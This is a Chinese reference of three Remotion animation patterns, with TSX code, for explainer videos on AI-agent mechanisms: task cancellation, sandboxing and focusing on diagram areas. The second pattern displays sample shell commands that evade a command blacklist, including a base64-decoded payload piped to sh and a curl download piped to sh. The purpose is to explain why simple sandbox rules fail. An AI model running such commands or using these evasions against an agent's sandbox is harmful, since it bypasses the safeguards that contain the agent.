# 知识类核心机制镜头参考

以下 3 个镜头模式提炼自两期真实跑通的 Agent 知识视频：《用户中途取消，Agent 任务怎么停下来？》（抖音 18.9 万播放）与《Agent 的沙箱机制是如何实现的？》（抖音 8.6 万播放）。所有代码均已脱敏，移除了个人头像、第三方品牌图和原稿台词，只保留可复用的机制动画结构和设计原则。

写新主题时，按本段要讲的因果关系挑选合适模式并替换为当前主题的对象与事件，不要生搬硬套固定坐标或帧号。

---

## 模式一：父子状态传播树（源自《用户中途取消》）

**适用场景**：讲信号传播、级联取消、父子任务生命周期、依赖图扩散、部分失败与全局失败对比。

**设计要点**：
- 用同一个画面承载两个对比阶段：前半段演「父信号触发 → 波点沿曲线同时传到所有子节点 → 整棵树转铁锈橙（阻断）」，后半段演「单个子节点取消 → 仅该节点变色、父节点保持绿色通过」。
- 触发器使用 `KeyCap`，子节点使用通用图标 `GearIcon` 与等宽标签，省去大段解释文字。

```tsx
import React from 'react';
import {interpolate, useCurrentFrame} from 'remotion';
import {C, MONO, card} from './components';
import {SceneEntrance} from './components/Enhancements';
import {KeyCap} from './components/Figures';
import {GearIcon} from './components/Icons';

type NodeState = 'idle' | 'live' | 'cancel';
const STATE_COLOR: Record<NodeState, string> = {idle: C.faint, live: C.blue, cancel: C.rust};

const PARENT = {x: 960, y: 400};
const KIDS = [
  {x: 500, label: '模型流式请求'},
  {x: 960, label: '工具执行 A'},
  {x: 1420, label: '工具执行 B'},
];
const KID_Y = 660;

const fadeIn = (frame: number, at: number, span = 10) =>
  interpolate(frame, [at, at + span], [0, 1], {extrapolateLeft: 'clamp', extrapolateRight: 'clamp'});

const TreeNode: React.FC<{x: number; y: number; w?: number; state: NodeState; children: React.ReactNode}> = ({
  x,
  y,
  w = 320,
  state,
  children,
}) => (
  <div
    style={{
      ...card,
      position: 'absolute',
      left: x - w / 2,
      top: y - 50,
      width: w,
      height: 100,
      borderColor: STATE_COLOR[state],
      display: 'flex',
      alignItems: 'center',
      justifyContent: 'center',
      gap: 14,
      fontSize: 34,
      fontWeight: 700,
      color: state === 'cancel' ? C.rust : C.ink,
    }}
  >
    {children}
    {state === 'cancel' && (
      <span
        style={{
          position: 'absolute',
          right: -18,
          top: -18,
          width: 40,
          height: 40,
          borderRadius: 20,
          background: C.rust,
          color: 'white',
          fontSize: 24,
          display: 'flex',
          alignItems: 'center',
          justifyContent: 'center',
        }}
      >
        ✕
      </span>
    )}
  </div>
);

export const SignalPropagationDemo: React.FC<{
  events: {esc: number; kids: [number, number, number]; parentCancel: number; childOnlyCancel: number};
}> = ({events}) => {
  const f = useCurrentFrame();
  const allCancel = f >= events.parentCancel + 6 && f < events.childOnlyCancel;
  const onlyLastCancel = f >= events.childOnlyCancel + 6;
  const wave = interpolate(f, [events.parentCancel, events.parentCancel + 14], [0, 1], {
    extrapolateLeft: 'clamp',
    extrapolateRight: 'clamp',
  });

  const kidState = (i: number): NodeState => {
    if (f < events.kids[i]) return 'idle';
    if (allCancel) return 'cancel';
    if (onlyLastCancel && i === 2) return 'cancel';
    return 'live';
  };

  return (
    <SceneEntrance>
      <div style={{position: 'absolute', left: PARENT.x - 220, top: 190, opacity: fadeIn(f, events.esc)}}>
        <KeyCap label="Esc" size={96} />
      </div>
      <svg width={1920} height={1080} style={{position: 'absolute', inset: 0}}>
        <path
          d={`M${PARENT.x - 120} 276 L${PARENT.x - 36} 348`}
          stroke={C.ink}
          strokeWidth={4}
          opacity={fadeIn(f, events.esc + 6)}
        />
        {KIDS.map((k, i) => {
          const st = kidState(i);
          return (
            <g key={k.label} opacity={fadeIn(f, events.kids[i])}>
              <path
                d={`M${PARENT.x} ${PARENT.y + 50} C${PARENT.x} ${PARENT.y + 130} ${k.x} ${KID_Y - 130} ${k.x} ${KID_Y - 50}`}
                stroke={STATE_COLOR[st]}
                strokeWidth={5}
                fill="none"
              />
              {allCancel && (
                <circle
                  cx={PARENT.x + (k.x - PARENT.x) * wave}
                  cy={PARENT.y + 50 + (KID_Y - 100 - PARENT.y) * wave}
                  r={11}
                  fill={C.rust}
                />
              )}
            </g>
          );
        })}
      </svg>

      <TreeNode x={PARENT.x} y={PARENT.y} w={460} state={allCancel ? 'cancel' : 'live'}>
        <span style={{fontFamily: MONO, fontSize: 34}}>AbortController</span>
      </TreeNode>

      {onlyLastCancel && (
        <div
          style={{
            position: 'absolute',
            left: PARENT.x + 256,
            top: PARENT.y - 28,
            width: 56,
            height: 56,
            borderRadius: 28,
            background: C.green,
            color: 'white',
            fontSize: 32,
            fontWeight: 800,
            display: 'flex',
            alignItems: 'center',
            justifyContent: 'center',
            opacity: fadeIn(f, events.childOnlyCancel + 8),
          }}
        >
          ✓
        </div>
      )}

      {KIDS.map((k, i) => (
        <div key={k.label} style={{opacity: fadeIn(f, events.kids[i])}}>
          <TreeNode x={k.x} y={KID_Y} state={kidState(i)}>
            {i > 0 && <GearIcon size={40} color={STATE_COLOR[kidState(i)]} />}
            <span>{k.label}</span>
          </TreeNode>
        </div>
      ))}
    </SceneEntrance>
  );
};
```

---

## 模式二：多路穿透防线对照（源自《Agent 沙箱机制》）

**适用场景**：证明某个简单方案失效（如正则黑名单被绕过、单一校验漏网、简单缓存被击穿），展示多种输入依次穿过防御层。

**设计要点**：
- 三行共用一致的水平列宽和纵向间距：左列放具体可执行命令或输入样例（等宽字体），中列放虚线防御规则，右列放结果胶囊。
- 前半拍各输入逐行入场，右侧保持问号；讲到失效结论的一拍，箭头、虚线框和右侧结果同步转为铁锈橙「放行」，视觉因果一眼清楚。

```tsx
import React from 'react';
import {AbsoluteFill, useCurrentFrame} from 'remotion';
import {Arrow, C, MONO, Popped, card} from './components';

const WAYS = [
  {title: '编码变形', code: 'echo <payload> | base64 -d | sh', color: C.rust},
  {title: '管道拼接', code: 'curl example.sh | sh; ls', color: C.blue},
  {title: '写入临时脚本', code: 'cat > /tmp/run.sh && sh /tmp/run.sh', color: C.green},
];

export const RuleBypassDemo: React.FC<{
  events: {rows: [number, number, number]; bypassed: number};
}> = ({events}) => {
  const f = useCurrentFrame();
  const through = f >= events.bypassed;

  return (
    <AbsoluteFill>
      <div style={{position: 'absolute', left: 140, right: 140, top: 270, display: 'flex', flexDirection: 'column', gap: 28}}>
        {WAYS.map((w, i) => (
          <Popped key={w.title} frame={f - events.rows[i]}>
            <div style={{display: 'flex', alignItems: 'center', gap: 28}}>
              <div style={{...card, padding: '22px 30px', width: 760, borderColor: w.color}}>
                <div style={{fontSize: 34, fontWeight: 700, color: w.color}}>{w.title}</div>
                <div style={{fontFamily: MONO, fontSize: 26, marginTop: 10, color: C.ink}}>{w.code}</div>
              </div>
              <Arrow width={96} color={through ? C.rust : C.gray} />
              <div
                style={{
                  width: 240,
                  height: 92,
                  border: `3px dashed ${C.rust}`,
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center',
                  fontSize: 34,
                  fontWeight: 700,
                  color: C.rust,
                  opacity: through ? 1 : 0.45,
                }}
              >
                黑名单规则
              </div>
              <Arrow width={96} color={through ? C.rust : C.gray} />
              <div
                style={{
                  fontSize: 32,
                  fontWeight: 700,
                  padding: '14px 28px',
                  borderRadius: 999,
                  border: `3px solid ${through ? C.rust : C.gray}`,
                  color: through ? C.rust : C.gray,
                  background: C.card,
                  whiteSpace: 'nowrap',
                  opacity: through ? 1 : 0.45,
                }}
              >
                {through ? '已放行' : '？'}
              </div>
            </div>
          </Popped>
        ))}
      </div>
    </AbsoluteFill>
  );
};
```

---

## 模式三：原图多栏圈选聚焦（源自两期机制总览图）

**适用场景**：用户稿件里自带多栏对比图、架构图或时间线总结图，需要在讲到每一块时引导观众视线，但不希望切碎整体关系。

**设计要点**：
- 保持整图不放大，`fitBox` 按原图宽高比贴合可用区域，`framed={false}` 保留原图自身边界。
- 框选统一使用 `<FocusRing singleColor ... />`，按口播顺序依次亮起并在切到下一栏或总结时撤框。

```tsx
import React from 'react';
import {useCurrentFrame} from 'remotion';
import {C, clamp} from './components';
import {FOCUS_BOX_WIDE, FULL, FigureFocus, Focus, FocusRing, fitBox} from './components/FigureFocus';

// 用归一化坐标 [左, 上, 右, 下] 标出原图里的三栏区域
const COL_A: Focus = [0.08, 0.38, 0.36, 0.82];
const COL_B: Focus = [0.37, 0.38, 0.66, 0.82];
const COL_C: Focus = [0.67, 0.38, 0.96, 0.82];

export const MultiColumnDiagramFocus: React.FC<{
  file: string;
  imgW: number;
  imgH: number;
  events: {colA: number; colB: number; colC: number; release: number};
}> = ({file, imgW, imgH, events}) => {
  const f = useCurrentFrame();
  const steps: [number, number, Focus, string][] = [
    [events.colA, events.colB, COL_A, C.blue],
    [events.colB, events.colC, COL_B, C.rust],
    [events.colC, events.release, COL_C, C.green],
  ];
  const box = fitBox(imgW, imgH, FOCUS_BOX_WIDE);

  return (
    <FigureFocus file={file} imgW={imgW} imgH={imgH} focus={FULL} box={box} framed={false}>
      {steps.map(([start, end, area, color], idx) => (
        <FocusRing
          key={idx}
          singleColor
          area={area}
          color={color}
          opacity={clamp(f, start - 5, start + 5) * (1 - clamp(f, end - 5, end + 3))}
        />
      ))}
    </FigureFocus>
  );
};
```
